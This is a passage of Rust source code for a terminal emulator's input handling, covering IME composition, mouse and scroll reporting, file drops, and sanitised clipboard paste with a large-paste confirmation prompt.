use std::ops::Range;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use alacritty_terminal::term::TermMode;
use gpui::{
    App, Bounds, ClipboardItem, Context, DragMoveEvent, InputHandler, KeyDownEvent, KeyUpEvent,
    MouseButton, MouseDownEvent, MouseMoveEvent, MouseUpEvent, Pixels, PromptLevel, ScrollDelta,
    ScrollWheelEvent, UTF16Selection, Window, point, px, size,
};
use serde_json::json;

use crate::AgentTerminal;
use crate::convenience::automation::AutomationAction;
use crate::convenience::input_method;
use crate::grid_cells::{
    SelectionPoint, extract_selection_text, logical_col_for_visual_col_row,
    normalize_selection_col, row_text_without_wide_spacers, visual_extra_cols_before_row,
};
use crate::keyboard::{
    KittyKeyEventType, encode_keystroke_with_mode, is_paste_shortcut, is_select_all_shortcut,
    is_upload_cancel_shortcut, is_zoom_in_shortcut, is_zoom_out_shortcut,
    should_defer_to_text_input, should_pass_through_while_input_locked,
};
use crate::macos_ax::NativeAxInputState;
use crate::remote_paste::{
    ImagePastePayload, all_existing_regular_files, extract_clipboard_image_payload,
    format_paths_for_paste, save_local_clipboard_image,
};
use crate::render::{
    STATUS_BAR_HEIGHT, TEXT_PADDING_X, measure_text_width, terminal_content_padding_y,
};
use crate::text_utils::{summarize_text_for_trace, utf16_substring, utf16_to_byte_index};

const FONT_SIZE_STEP: f32 = 1.0;
const PASTE_GUARD_MIN_LINES: usize = 4;
const PASTE_GUARD_MIN_CHARS: usize = 120;
const PASTE_GUARD_NON_ASCII_RATIO: f32 = 0.35;
const AX_OVERRIDE_GUARD_WINDOW: Duration = Duration::from_millis(250);

#[derive(Clone, Copy, Debug)]
struct PasteRisk {
    line_count: usize,
    char_count: usize,
    non_ascii_ratio: f32,
}

pub(crate) struct AgentTerminalInputHandler {
    terminal: gpui::Entity<AgentTerminal>,
    element_bounds: Bounds<Pixels>,
}

#[derive(Clone, Copy, Debug, Default)]
pub(crate) struct FocusActivationMouseGuard {
    button: Option<MouseButton>,
}

impl FocusActivationMouseGuard {
    fn should_suppress_mouse_down(&mut self, first_mouse: bool, button: MouseButton) -> bool {
        if first_mouse && button == MouseButton::Left {
            self.button = Some(button);
            return true;
        }
        // 非 first_mouse 按下说明上一次激活点击已结束（即使其 release 落在窗外），清理避免误吞下次 release（COR-8）。
        self.clear();
        false
    }

    pub(crate) fn clear(&mut self) {
        self.button = None;
    }

    fn should_suppress_mouse_move(&self, pressed: Option<MouseButton>) -> bool {
        self.button.is_some() && pressed == self.button
    }

    fn should_suppress_mouse_up(&mut self, button: MouseButton) -> bool {
        let matched = self.button == Some(button);
        if matched {
            self.button = None;
        }
        matched
    }
}

#[derive(Clone, Copy, Debug, Default)]
pub(crate) struct ExternalFileDragState {
    active: bool,
}

impl ExternalFileDragState {
    pub(crate) fn update_hover(&mut self, hovering_terminal: bool) {
        self.active = hovering_terminal;
    }

    pub(crate) fn finish(&mut self) {
        self.active = false;
    }

    fn should_suppress_mouse_move(&mut self, pressed: Option<MouseButton>) -> bool {
        if !self.active {
            return false;
        }
        self.active = pressed == Some(MouseButton::Left);
        self.active
    }

    fn should_suppress_mouse_up(&self, button: MouseButton) -> bool {
        self.active && button == MouseButton::Left
    }
}

impl AgentTerminalInputHandler {
    pub(crate) fn new(
        element_bounds: Bounds<Pixels>,
        terminal: gpui::Entity<AgentTerminal>,
    ) -> Self {
        Self {
            terminal,
            element_bounds,
        }
    }
}

impl InputHandler for AgentTerminalInputHandler {
    fn selected_text_range(
        &mut self,
        _ignore_disabled_input: bool,
        _window: &mut Window,
        cx: &mut App,
    ) -> Option<UTF16Selection> {
        self.terminal.update(cx, |terminal, _| {
            // 这里描述本地组合串，不是 shell 输入行。tmux 的备用屏幕也需要有效
            // 插入点；返回 None 会被 AppKit 转为 NSNotFound，影响听写启动。
            let selection = ime_selection_for_marked_text(terminal.ime_marked_text.as_deref());
            terminal.log_input_event_with(
                "ime_selected_text_range",
                || json!({ "caret_utf16": selection.range.end }),
            );
            Some(selection)
        })
    }

    fn marked_text_range(
        &mut self,
        _window: &mut Window,
        cx: &mut App,
    ) -> Option<std::ops::Range<usize>> {
        self.terminal
            .read(cx)
            .ime_marked_text
            .as_ref()
            .map(|text| 0..text.encode_utf16().count())
    }

    fn text_for_range(
        &mut self,
        range_utf16: Range<usize>,
        adjusted_range: &mut Option<Range<usize>>,
        _window: &mut Window,
        cx: &mut App,
    ) -> Option<String> {
        let terminal = self.terminal.read(cx);
        let Some(marked_text) = terminal.ime_marked_text.as_ref() else {
            *adjusted_range = None;
            return None;
        };
        let len = marked_text.encode_utf16().count();
        if len == 0 {
            *adjusted_range = Some(0..0);
            return Some(String::new());
        }

        let start = range_utf16.start.min(len);
        let end = range_utf16.end.min(len);
        if start >= end {
            // 空 range 查询返回空串（COR-15）：此前返回整个 marked text 并把
            // range 改写成 0..len，IME 拿到与询问语义不符的答案。
            *adjusted_range = Some(start..start);
            return Some(String::new());
        }

        *adjusted_range = Some(start..end);
        Some(utf16_substring(marked_text, start..end).unwrap_or_default())
    }

    fn replace_text_in_range(
        &mut self,
        replacement_range: Option<Range<usize>>,
        text: &str,
        window: &mut Window,
        cx: &mut App,
    ) {
        self.terminal.update(cx, |terminal, cx| {
            if terminal.is_input_locked() {
                terminal.ime_marked_text = None;
                return;
            }
            terminal.ensure_snapshot_fresh();
            // 这里**必须**丢弃而不是提交：输入法正在提交最终文本，它就在下面的 `text`
            // 参数里，再提交一次 marked text 会变成双重插入。
            // 记住"是否存在组合"：组合提交时 AppKit 传来的 replacement_range 指向的是
            // **marked 区间**（相对组合串），拿它去改已提交的输入行会毁掉行首内容。
            let had_marked_text = terminal.ime_marked_text.take().is_some();
            terminal.trace_input_with(|| {
                format!(
                    "ime replace_text_in_range len={} text={}",
                    text.len(),
                    summarize_text_for_trace(text)
                )
            });
            terminal.log_input_event_with("ime_replace_text_in_range", || {
                json!({
                    "replacement_range": format!("{:?}", replacement_range),
                    "text": terminal.input_log_text_value(text),
                    "before_line": terminal.input_log_text_value(terminal.input_mirror.line()),
                    "before_cursor_utf16": terminal.input_mirror.cursor_utf16(),
                })
            });

            // 带 range 的替换（听写、自动纠错、日文再变换改**已提交**文本）走影子模型
            // 重写（COR-13）：改模型里的对应区间，然后整行 Ctrl-U 重写并退回光标。
            if let Some(range) = replacement_range
                && !had_marked_text
                && !terminal.snapshot.alt_screen
                && range.start < range.end
                && range.end <= terminal.input_mirror.len_utf16()
            {
                terminal
                    .input_mirror
                    .replace_range_utf16(range.start, range.end, text);
                terminal.rewrite_terminal_input_line();
            } else {
                terminal.input_mirror.insert_at_cursor(text);
                terminal.write_text_input(text);
            }
            terminal.log_input_event_with("ime_replace_text_in_range_applied", || {
                json!({
                    "after_line": terminal.input_log_text_value(terminal.input_mirror.line()),
                    "after_cursor_utf16": terminal.input_mirror.cursor_utf16(),
                })
            });
            window.invalidate_character_coordinates();
            cx.notify();
        });
    }

    fn replace_and_mark_text_in_range(
        &mut self,
        range_utf16: Option<Range<usize>>,
        new_text: &str,
        new_selected_range: Option<Range<usize>>,
        window: &mut Window,
        cx: &mut App,
    ) {
        self.terminal.update(cx, |terminal, cx| {
            if terminal.is_input_locked() {
                terminal.ime_marked_text = None;
                return;
            }
            terminal
                .trace_input_with(|| format!("ime replace_and_mark_text len={}", new_text.len()));
            terminal.log_input_event_with("ime_replace_and_mark_text", || {
                json!({
                    "text": terminal.input_log_text_value(new_text),
                    "replacement_range": format!("{:?}", range_utf16),
                    "selected_range": format!("{:?}", new_selected_range),
                })
            });
            terminal.ime_marked_text = (!new_text.is_empty()).then(|| new_text.to_string());
            window.invalidate_character_coordinates();
            cx.notify();
        });
    }

    fn unmark_text(&mut self, window: &mut Window, cx: &mut App) {
        self.terminal.update(cx, |terminal, cx| {
            if terminal.is_input_locked() {
                terminal.ime_marked_text = None;
                return;
            }
            // NSTextInputClient 规定 unmarkText 要"把 marked text 作为正常文本插入"，
            // 不是丢弃。某些输入法（以及切换输入源、系统强制结束组合）走的正是这条路收尾。
            let committed = terminal.commit_ime_marked_text();
            terminal.log_input_event_with("ime_unmark_text", || json!({ "committed": committed }));
            terminal.trace_input_with(|| format!("ime unmark_text committed={committed}"));
            window.invalidate_character_coordinates();
            cx.notify();
        });
    }

    fn bounds_for_range(
        &mut self,
        range_utf16: Range<usize>,
        window: &mut Window,
        cx: &mut App,
    ) -> Option<Bounds<Pixels>> {
        let element_bounds = self.element_bounds;
        self.terminal.update(cx, |terminal, _| {
            terminal.ensure_snapshot_fresh();
            let mut bounds = terminal.ime_cursor_bounds(element_bounds);
            if let Some(marked_text) = terminal.ime_marked_text.as_ref() {
                // 候选窗横向偏移按**真实字形宽度**计（COR-5）：渲染用 shape_line 画
                // 组合串，这里必须用同一把尺子量 range 起点之前的前缀。
                let prefix = utf16_substring(
                    marked_text,
                    0..range_utf16.start.min(marked_text.encode_utf16().count()),
                )
                .unwrap_or_default();
                if !prefix.is_empty() {
                    bounds.origin.x += measure_text_width(
                        window,
                        &terminal.font_family,
                        terminal.font_fallbacks.as_ref(),
                        terminal.font_size,
                        &prefix,
                    );
                }
            }
            Some(bounds)
        })
    }

    fn character_index_for_point(
        &mut self,
        _point: gpui::Point<Pixels>,
        _window: &mut Window,
        _cx: &mut App,
    ) -> Option<usize> {
        None
    }

    fn apple_press_and_hold_enabled(&mut self) -> bool {
        false
    }
}

impl AgentTerminal {
    /// 把悬挂的 IME 组合文本按"正常文本"提交掉，返回是否真的提交了内容。
    ///
    /// NSTextInputClient 对 `unmarkText` 的规定就是"把 marked text 作为正常文本插入"，
    /// 而此前**所有**中断路径（unmarkText、失焦、点击、粘贴、拖放）都是直接扔掉——
    /// 用户已经敲进去的一整段拼音/汉字静默消失，属数据丢失。
    ///
    /// 只动模型和 PTY。平台侧的组合状态要由调用方接着 discard（`discardMarkedText`），
    /// 否则输入法之后可能把同一段内容再 insertText 一次，变成双重输入。
    ///
    /// 另有两处**故意**直接丢弃而不走这里，别顺手改掉：
    /// - `replace_text_in_range`：那是输入法在提交最终文本，它自带 `text` 参数，
    ///   再提交一次 marked text 就是双重插入。
    /// - `apply_external_ax_input_state`：外部工具整行替换输入行，提交 marked text
    ///   会先往 PTY 写一段随后又被模型覆盖掉的内容，直接把两者搞不一致。
    pub(crate) fn commit_ime_marked_text(&mut self) -> bool {
        let Some(text) = self.ime_marked_text.take().filter(|text| !text.is_empty()) else {
            return false;
        };

        self.trace_input_with(|| {
            format!(
                "ime commit marked text len={} value={}",
                text.len(),
                summarize_text_for_trace(&text)
            )
        });
        self.log_input_event_with("ime_commit_marked_text", || {
            json!({
                "text": self.input_log_text_value(&text),
                "before_line": self.input_log_text_value(self.input_mirror.line()),
                "before_cursor_utf16": self.input_mirror.cursor_utf16(),
            })
        });

        self.input_mirror.insert_at_cursor(&text);
        self.write_text_input(&text);
        true
    }

    /// 在插入"外部来源的文本"（粘贴、文件拖放）之前收尾 IME 组合。
    ///
    /// 提交模型侧内容 + 让平台丢掉组合状态，两者必须成对，否则输入法之后会把同一段
    /// 内容再 insertText 一次。
    pub(crate) fn commit_marked_text_before_external_input(
        &mut self,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if !self.commit_ime_marked_text() {
            return;
        }

        crate::convenience::input_method::discard_text_input_context_marked_text(window);
        window.invalidate_character_coordinates();
        cx.notify();
    }

    pub(crate) fn write_text_input(&mut self, text: &str) {
        if text.is_empty() {
            return;
        }
        self.log_text_input(text);
        self.write_bytes(text.as_bytes());
    }

    pub(crate) fn write_paste_input(&mut self, text: &str) {
        if text.is_empty() {
            return;
        }
        // 单遍完成换行统一为 \r 并剥除 ESC（避免注入转义序列或逃出 bracketed paste）；
        // 0x1b / \r / \n 均 < 0x80，不会出现在多字节 UTF-8 续字节中，直接按字节过滤。
        let bytes = text.as_bytes();
        let mut sanitized = Vec::with_capacity(bytes.len());
        let mut i = 0usize;
        while i < bytes.len() {
            match bytes[i] {
                0x1b => i += 1,
                b'\r' if bytes.get(i + 1) == Some(&b'\n') => {
                    sanitized.push(b'\r');
                    i += 2;
                }
                b'\n' => {
                    sanitized.push(b'\r');
                    i += 1;
                }
                b => {
                    sanitized.push(b);
                    i += 1;
                }
            }
        }
        if sanitized.is_empty() {
            return;
        }
        if self.term.mode().contains(TermMode::BRACKETED_PASTE) {
            let text_str = std::str::from_utf8(&sanitized).unwrap_or("");
            self.log_text_input(text_str);
            let mut framed = Vec::with_capacity(sanitized.len() + 12);
            framed.extend_from_slice(b"\x1b[200~");
            framed.extend_from_slice(&sanitized);
            framed.extend_from_slice(b"\x1b[201~");
            self.write_bytes(&framed);
        } else {
            self.write_text_input(std::str::from_utf8(&sanitized).unwrap_or(""));
        }
    }

    fn log_text_input(&self, text: &str) {
        self.trace_input_with(|| {
            format!(
                "text-input len={} value={}",
                text.len(),
                summarize_text_for_trace(text)
            )
        });
        self.log_input_event_with(
            "write_text_input",
            || json!({ "text": self.input_log_text_value(text), "len": text.len() }),
        );
    }

    pub(crate) fn write_dropped_paths_input(&mut self, paths: &gpui::ExternalPaths) {
        let text = dropped_paths_text(paths.paths());
        if text.is_empty() {
            return;
        }

        self.mark_local_key_activity();
        self.input_mirror.insert_at_cursor(&text);
        self.write_text_input(&text);
        self.trace_input_with(|| {
            format!(
                "file-drop paths={} text={}",
                paths.paths().len(),
                summarize_text_for_trace(&text)
            )
        });
        self.log_input_event_with("file_drop", || {
            json!({
                "path_count": paths.paths().len(),
                "text": self.input_log_text_value(&text),
                "input_line": self.input_log_text_value(self.input_mirror.line()),
                "input_cursor_utf16": self.input_mirror.cursor_utf16(),
            })
        });
    }

    pub(crate) fn rewrite_terminal_input_line(&mut self) {
        let line = self.input_mirror.line();
        let tail = tail_chars_after_cursor(line, self.input_mirror.cursor_utf16());
        let mut payload = Vec::with_capacity(1 + line.len() + tail * 3);
        payload.push(0x15); // Ctrl-U clears shell input line.
        payload.extend_from_slice(line.as_bytes());
        for _ in 0..tail {
            payload.extend_from_slice(b"\x1b[D");
        }
        self.write_bytes(&payload);
    }

    fn content_origin_for_bounds(
        &self,
        bounds: Bounds<Pixels>,
        line_height: Pixels,
    ) -> gpui::Point<Pixels> {
        let padding_y = terminal_content_padding_y(
            bounds.size.height,
            line_height,
            self.grid_size.rows as usize,
        );
        point(
            bounds.origin.x + TEXT_PADDING_X,
            bounds.origin.y + padding_y,
        )
    }

    pub(crate) fn ime_cursor_bounds(&self, element_bounds: Bounds<Pixels>) -> Bounds<Pixels> {
        let cell_width = self.cell_width.max(px(1.0));
        let line_height = self.line_height();
        let origin = self.content_origin_for_bounds(element_bounds, line_height);
        // 与渲染同源的视觉偏移：强制双宽字符会把光标右移若干视觉列。
        let extra_cols = self
            .snapshot
            .cells
            .get(self.snapshot.cursor_row)
            .map(|row| visual_extra_cols_before_row(row, self.snapshot.cursor_col))
            .unwrap_or(0.0);
        Bounds::new(
            point(
                origin.x + (self.snapshot.cursor_col as f32 + extra_cols) * cell_width,
                origin.y + self.snapshot.cursor_row as f32 * line_height,
            ),
            size(cell_width.max(px(2.0)), line_height),
        )
    }

    pub(crate) fn on_mouse_move(
        &mut self,
        event: &MouseMoveEvent,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if self.is_input_locked() {
            cx.stop_propagation();
            return;
        }
        if self
            .external_file_drag
            .should_suppress_mouse_move(event.pressed_button)
            || self
                .focus_activation_mouse
                .should_suppress_mouse_move(event.pressed_button)
        {
            cx.stop_propagation();
            return;
        }

        if self.selection.is_dragging() {
            if event.pressed_button != self.selection.drag_button() {
                return;
            }

            self.ensure_snapshot_fresh();
            let (row, col) = self.mouse_grid_point(event.position, window);
            if self.update_selection_focus(row, col) {
                self.trace_input_with(|| {
                    format!(
                        "selection move button={:?} row={} col={}",
                        event.pressed_button, row, col
                    )
                });
                cx.notify();
            }
            cx.stop_propagation();
            return;
        }

        let mode = *self.term.mode();
        if !mode.intersects(TermMode::MOUSE_MOTION | TermMode::MOUSE_DRAG) || event.modifiers.shift
        {
            return;
        }

        let Some(button_code) = mouse_move_button_code(event.pressed_button) else {
            return;
        };

        if mode.contains(TermMode::MOUSE_DRAG) && button_code == 35 {
            return;
        }

        self.ensure_snapshot_fresh();
        let (row, col) = self.mouse_grid_point(event.position, window);
        if self.last_mouse_report == Some((row, col, button_code)) {
            return;
        }

        if let Some(bytes) = encode_mouse_report(row, col, button_code, true, event.modifiers, mode)
        {
            self.write_bytes(&bytes);
            self.last_mouse_report = Some((row, col, button_code));
            self.stop_and_maybe_notify(cx);
        }
    }

    pub(crate) fn on_scroll_wheel(
        &mut self,
        event: &ScrollWheelEvent,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if self.is_input_locked() {
            cx.stop_propagation();
            return;
        }
        let mode = *self.term.mode();
        let (x_steps, y_steps) = self.scroll_steps(event);
        if (x_steps == 0 && y_steps == 0) || event.modifiers.shift {
            return;
        }

        let handled = if mode.intersects(TermMode::MOUSE_MODE) {
            self.ensure_snapshot_fresh();
            let (row, col) = self.mouse_grid_point(event.position, window);
            self.repeat_wheel_report(row, col, x_steps, y_steps, event.modifiers, mode)
        } else if mode.contains(TermMode::ALT_SCREEN | TermMode::ALTERNATE_SCROLL) {
            let bytes = encode_alt_scroll_bytes(x_steps, y_steps);
            if !bytes.is_empty() {
                self.write_bytes(&bytes);
                true
            } else {
                false
            }
        } else {
            false
        };

        if handled {
            self.stop_and_maybe_notify(cx);
        }
    }

    pub(crate) fn on_external_paths_drop(
        &mut self,
        paths: &gpui::ExternalPaths,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if self.is_input_locked() {
            self.external_file_drag.finish();
            return Self::stop_and_notify(cx);
        }
        self.commit_marked_text_before_external_input(window, cx);
        if all_existing_regular_files(paths.paths())
            && let Some(target) = self.active_ssh_target()
        {
            self.external_file_drag.finish();
            self.start_remote_image_upload(
                target,
                ImagePastePayload::LocalFiles(paths.paths().to_vec()),
                cx,
            );
            return Self::stop_and_notify(cx);
        }
        self.write_dropped_paths_input(paths);
        self.external_file_drag.finish();
        Self::stop_and_notify(cx);
    }

    pub(crate) fn on_external_paths_drag_move(
        &mut self,
        event: &DragMoveEvent<gpui::ExternalPaths>,
        _window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        self.external_file_drag
            .update_hover(event.bounds.contains(&event.event.position));
        if self.external_file_drag.active {
            cx.stop_propagation();
        }
    }

    fn link_at_position(
        &mut self,
        position: gpui::Point<Pixels>,
        window: &mut Window,
    ) -> Option<String> {
        self.ensure_snapshot_fresh();
        let (row, col) = self.mouse_grid_point(position, window);
        self.snapshot
            .cells
            .get(row)?
            .get(col)?
            .link()
            .map(str::to_string)
    }

    fn forward_mouse_button_report(
        &mut self,
        button: MouseButton,
        pressed: bool,
        position: gpui::Point<Pixels>,
        modifiers: gpui::Modifiers,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let mode = *self.term.mode();
        if mode.intersects(TermMode::MOUSE_MODE)
            && !modifiers.shift
            && let Some(code) = mouse_button_code(button)
        {
            self.ensure_snapshot_fresh();
            let (row, col) = self.mouse_grid_point(position, window);
            if let Some(bytes) = encode_mouse_report(row, col, code, pressed, modifiers, mode) {
                self.write_bytes(&bytes);
                self.stop_and_maybe_notify(cx);
            }
        }
    }

    pub(crate) fn on_mouse_down(
        &mut self,
        event: &MouseDownEvent,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if self.is_input_locked() {
            self.external_file_drag.finish();
            self.focus_activation_mouse
                .should_suppress_mouse_down(event.first_mouse, event.button);
            window.focus(&self.focus_handle, cx);
            return Self::stop_and_notify(cx);
        }
        self.external_file_drag.finish();
        self.restore_focus_and_ime_context(window, cx);
        self.last_mouse_report = None;
        self.trace_input_with(|| {
            format!(
                "mouse down button={:?} first_mouse={} modifiers={:?}",
                event.button, event.first_mouse, event.modifiers
            )
        });

        if self
            .focus_activation_mouse
            .should_suppress_mouse_down(event.first_mouse, event.button)
        {
            self.trace_input_with(|| {
                format!(
                    "focus activation mouse suppressed button={:?}",
                    event.button
                )
            });
            return Self::stop_and_notify(cx);
        }

        let m = event.modifiers;
        if event.button == MouseButton::Left
            && m.platform
            && !m.control
            && !m.alt
            && !m.shift
            && let Some(uri) = self.link_at_position(event.position, window)
        {
            cx.open_url(&uri);
            self.debug.set_note(Some(format!("opened url: {uri}")));
            return Self::stop_and_notify(cx);
        }

        if event.button == MouseButton::Left && m.shift {
            self.ensure_snapshot_fresh();
            let (row, col) = self.mouse_grid_point(event.position, window);
            self.start_selection(row, col, MouseButton::Left);
            self.trace_input_with(|| format!("selection start button=Left row={row} col={col}"));
            return Self::stop_and_notify(cx);
        }

        self.forward_mouse_button_report(event.button, true, event.position, m, window, cx);
    }

    pub(crate) fn on_mouse_up(
        &mut self,
        event: &MouseUpEvent,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        if self.is_input_locked() {
            self.focus_activation_mouse
                .should_suppress_mouse_up(event.button);
            cx.stop_propagation();
            return;
        }
        if self
            .external_file_drag
            .should_suppress_mouse_up(event.button)
        {
            return;
        }
        if self
            .focus_activation_mouse
            .should_suppress_mouse_up(event.button)
        {
            self.trace_input_with(|| {
                format!(
                    "focus activation mouse release suppressed button={:?}",
                    event.button
                )
            });
            return Self::stop_and_notify(cx);
        }

        if self.selection.is_dragging() && self.selection.drag_button() == Some(event.button) {
            self.ensure_snapshot_fresh();
            let (row, col) = self.mouse_grid_point(event.position, window);
            self.update_selection_focus(row, col);
            let copied = self.copy_current_selection_to_clipboard(cx);
            self.debug.set_note(Some(
                if copied {
                    "selection copied to clipboard"
                } else {
                    "selection empty, nothing copied"
                }
                .to_string(),
            ));
            self.trace_input_with(|| {
                format!(
                    "selection finish button={:?} row={row} col={col} copied={copied}",
                    event.button
                )
            });
            self.selection.clear();
            return Self::stop_and_notify(cx);
        }

        self.forward_mouse_button_report(
            event.button,
            false,
            event.position,
            event.modifiers,
            window,
            cx,
        );
        self.last_mouse_report = None;
    }

    fn repeat_wheel_report(
        &mut self,
        row: usize,
        col: usize,
        x_steps: i32,
        y_steps: i32,
        modifiers: gpui::Modifiers,
        mode: TermMode,
    ) -> bool {
        let mut combined = Vec::new();
        for (steps, pos_code, neg_code) in [(y_steps, 64u8, 65u8), (x_steps, 66u8, 67u8)] {
            if steps == 0 {
                continue;
            }
            let code = if steps > 0 { pos_code } else { neg_code };
            if let Some(bytes) = encode_mouse_report(row, col, code, true, modifiers, mode) {
                combined.reserve(bytes.len() * steps.unsigned_abs() as usize);
                for _ in 0..steps.unsigned_abs() {
                    combined.extend_from_slice(&bytes);
                }
            }
        }
        if combined.is_empty() {
            return false;
        }
        self.write_bytes(&combined);
        true
    }

    fn scroll_steps(&mut self, event: &ScrollWheelEvent) -> (i32, i32) {
        match event.delta {
            ScrollDelta::Lines(lines) => (lines.x as i32, lines.y as i32),
            ScrollDelta::Pixels(pixels) => {
                let cell_width = f32::from(self.cell_width.max(px(1.0)));
                let line_height = f32::from(self.line_height().max(px(1.0)));

                self.mouse_scroll_accum_x += f32::from(pixels.x);
                self.mouse_scroll_accum_y += f32::from(pixels.y);

                let x_steps = (self.mouse_scroll_accum_x / cell_width) as i32;
                let y_steps = (self.mouse_scroll_accum_y / line_height) as i32;

                self.mouse_scroll_accum_x %= cell_width;
                self.mouse_scroll_accum_y %= line_height;

                (x_steps, y_steps)
            }
        }
    }

    fn mouse_grid_point(
        &self,
        position: gpui::Point<Pixels>,
        window: &mut Window,
    ) -> (usize, usize) {
        let line_height = self.line_height().max(px(1.0));
        let cell_width = self.cell_width.max(px(1.0));

        let origin = if let Some(bounds) = *self.canvas_bounds.lock() {
            self.content_origin_for_bounds(bounds, line_height)
        } else {
            let status_height = if self.show_status_bar {
                STATUS_BAR_HEIGHT
            } else {
                px(0.0)
            };
            let surface_height = (window.viewport_size().height - status_height).max(line_height);
            point(
                TEXT_PADDING_X,
                status_height
                    + terminal_content_padding_y(
                        surface_height,
                        line_height,
                        self.grid_size.rows as usize,
                    ),
            )
        };

        let raw_visual_col = (position.x - origin.x) / cell_width;
        let raw_row = ((position.y - origin.y) / line_height).floor() as i32;

        let max_col = self.grid_size.cols.saturating_sub(1) as usize;
        let max_row = self.grid_size.rows.saturating_sub(1) as i32;

        let row = raw_row.clamp(0, max_row) as usize;
        // 视觉列 → 逻辑列必须与渲染共用同一逆映射（DSP-4）：`--double-width-chars`
        // 下渲染给强制双宽字符累加了 extra_visual_cols，纯线性除法会让点击命中
        // 相对 hover 高亮整体右偏。
        let col = match self.snapshot.cells.get(row) {
            Some(cells) if !cells.is_empty() => {
                logical_col_for_visual_col_row(cells, raw_visual_col.floor()).min(max_col)
            }
            _ => (raw_visual_col.floor() as i32).clamp(0, max_col as i32) as usize,
        };
        (row, col)
    }

    fn stop_and_notify(cx: &mut Context<Self>) {
        cx.stop_propagation();
        cx.notify();
    }

    fn stop_and_maybe_notify(&self, cx: &mut Context<Self>) {
        cx.stop_propagation();
        if self.show_status_bar {
            cx.notify();
        }
    }

    fn handle_paste_shortcut(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        self.mark_local_key_activity();
        self.debug.record_key_event();
        self.commit_marked_text_before_external_input(window, cx);
        let Some(item) = cx.read_from_clipboard() else {
            return;
        };

        let ssh_target = self.active_ssh_target();
        if let Some(image_payload) = extract_clipboard_image_payload(&item, ssh_target.is_some()) {
            if let Some(target) = ssh_target {
                self.start_remote_image_upload(target, image_payload, cx);
                return;
            }
            match image_payload {
                ImagePastePayload::LocalFiles(paths) => {
                    let strings: Vec<String> = paths
                        .iter()
                        .map(|p| p.to_string_lossy().into_owned())
                        .collect();
                    let text = format_paths_for_paste(&strings);
                    if !text.is_empty() {
                        self.input_mirror.insert_at_cursor(&text);
                        self.write_paste_input(&text);
                    }
                    return;
                }
                ImagePastePayload::ClipboardBytes { format, bytes } => {
                    match save_local_clipboard_image(format, bytes) {
                        Ok(path) => {
                            let text =
                                format_paths_for_paste(&[path.to_string_lossy().into_owned()]);
                            self.input_mirror.insert_at_cursor(&text);
                            self.write_paste_input(&text);
                        }
                        Err(err) => {
                            self.set_image_paste_notice(err, true, cx);
                        }
                    }
                    return;
                }
            }
        }

        let Some(text) = item.text() else {
            return;
        };
        if let Some(risk) = evaluate_paste_risk(&text) {
            if self.paste_guard_prompt_open {
                self.debug
                    .set_note(Some("paste confirmation already open".to_string()));
                return;
            }
            self.paste_guard_prompt_open = true;
            let detail = format!(
                "{} lines, {} chars, {:.0}% non-ASCII text.\nPaste anyway?",
                risk.line_count,
                risk.char_count,
                risk.non_ascii_ratio * 100.0
            );
            let answer = window.prompt(
                PromptLevel::Warning,
                "Large multi-line paste detected",
                Some(&detail),
                &["Paste", "Cancel"],
                cx,
            );
            cx.spawn(
                async move |this: gpui::WeakEntity<AgentTerminal>, cx: &mut gpui::AsyncApp| {
                    let allowed = answer.await.ok() == Some(0);
                    let _ = this.update(cx, move |this, cx| {
                        this.paste_guard_prompt_open = false;
                        if allowed {
                            this.input_mirror.insert_at_cursor(&text);
                            this.write_paste_input(&text);
                            this.debug
                                .set_note(Some("large paste confirmed".to_string()));
                        } else {
                            this.debug
                                .set_note(Some("large paste canceled".to_string()));
                        }
                        cx.notify();
                    });
                },
            )
            .detach();
        } else {
            self.input_mirror.insert_at_cursor(&text);
            self.write_paste_input(&text);
        }
    }

    pub(crate) fn on_key_down(
        &mut self,
        event: &KeyDownEvent,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        self.trace_input_with(|| {
            format!(
                "keydown key={:?} key_char={:?} modifiers={:?}",
                event.keystroke.key, event.keystroke.key_char, event.keystroke.modifiers
            )
        });
        self.log_input_event_with("keydown", || {
            json!({
                "key": event.keystroke.key,
                "key_char": event.keystroke.key_char,
                "modifiers": format!("{:?}", event.keystroke.modifiers),
                "input_line": self.input_log_text_value(self.input_mirror.line()),
                "input_cursor_utf16": self.input_mirror.cursor_utf16(),
            })
        });

        if self.is_input_locked() {
            if is_upload_cancel_shortcut(&event.keystroke) {
                self.cancel_active_image_paste(cx);
                return Self::stop_and_notify(cx);
            }
            if is_zoom_in_shortcut(&event.keystroke) {
                self.debug.record_key_event();
                self.adjust_font_size(px(FONT_SIZE_STEP), window);
                return Self::stop_and_notify(cx);
            }
            if is_zoom_out_shortcut(&event.keystroke) {
                self.debug.record_key_event();
                self.adjust_font_size(px(-FONT_SIZE_STEP), window);
                return Self::stop_and_notify(cx);
            }
            if should_pass_through_while_input_locked(&event.keystroke) {
                return;
            }
            cx.stop_propagation();
            return;
        }

        self.run_key_down_automations(event, window, cx);

        let zoom_delta = if is_zoom_in_shortcut(&event.keystroke) {
            Some(px(FONT_SIZE_STEP))
        } else if is_zoom_out_shortcut(&event.keystroke) {
            Some(px(-FONT_SIZE_STEP))
        } else {
            None
        };
        if let Some(delta) = zoom_delta {
            self.debug.record_key_event();
            self.adjust_font_size(delta, window);
            return Self::stop_and_notify(cx);
        }

        if is_select_all_shortcut(&event.keystroke) {
            self.ensure_snapshot_fresh();
            self.mark_local_key_activity();
            self.debug.record_key_event();
            // Cmd+A 清空 shell 输入行；alt screen（vim/less）下忽略避免误发 Ctrl-U。
            if self.snapshot.alt_screen {
                self.trace_input("keydown cmd-a ignored on alt screen");
            } else {
                self.input_mirror.clear();
                self.write_bytes(&[0x15]);
                self.trace_input("keydown cmd-a clear current input line");
            }
            return Self::stop_and_notify(cx);
        }

        if is_paste_shortcut(&event.keystroke) {
            self.handle_paste_shortcut(window, cx);
            return Self::stop_and_notify(cx);
        }

        let mode = *self.term.mode();
        if should_defer_to_text_input(&event.keystroke, self.option_as_meta)
            && !mode.contains(TermMode::REPORT_ALL_KEYS_AS_ESC)
        {
            self.mark_local_key_activity();
